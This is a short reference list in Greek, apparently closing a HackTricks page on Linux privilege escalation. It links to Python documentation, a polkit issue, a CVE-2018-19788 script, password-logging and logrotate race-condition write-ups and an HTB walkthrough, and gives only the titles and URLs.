- [32] [Τεκμηρίωση του Python importlib](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit ζήτημα #74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Tweet του @paragonsec](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Καταγραφή κωδικών πρόσβασης στο Linux](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - Λεπτομέρειες για μια συνθήκη ανταγωνισμού στο Logrotate](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Τεκμηρίωση Python 3.10 – `site` και αρχεία ρυθμίσεων διαδρομών](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
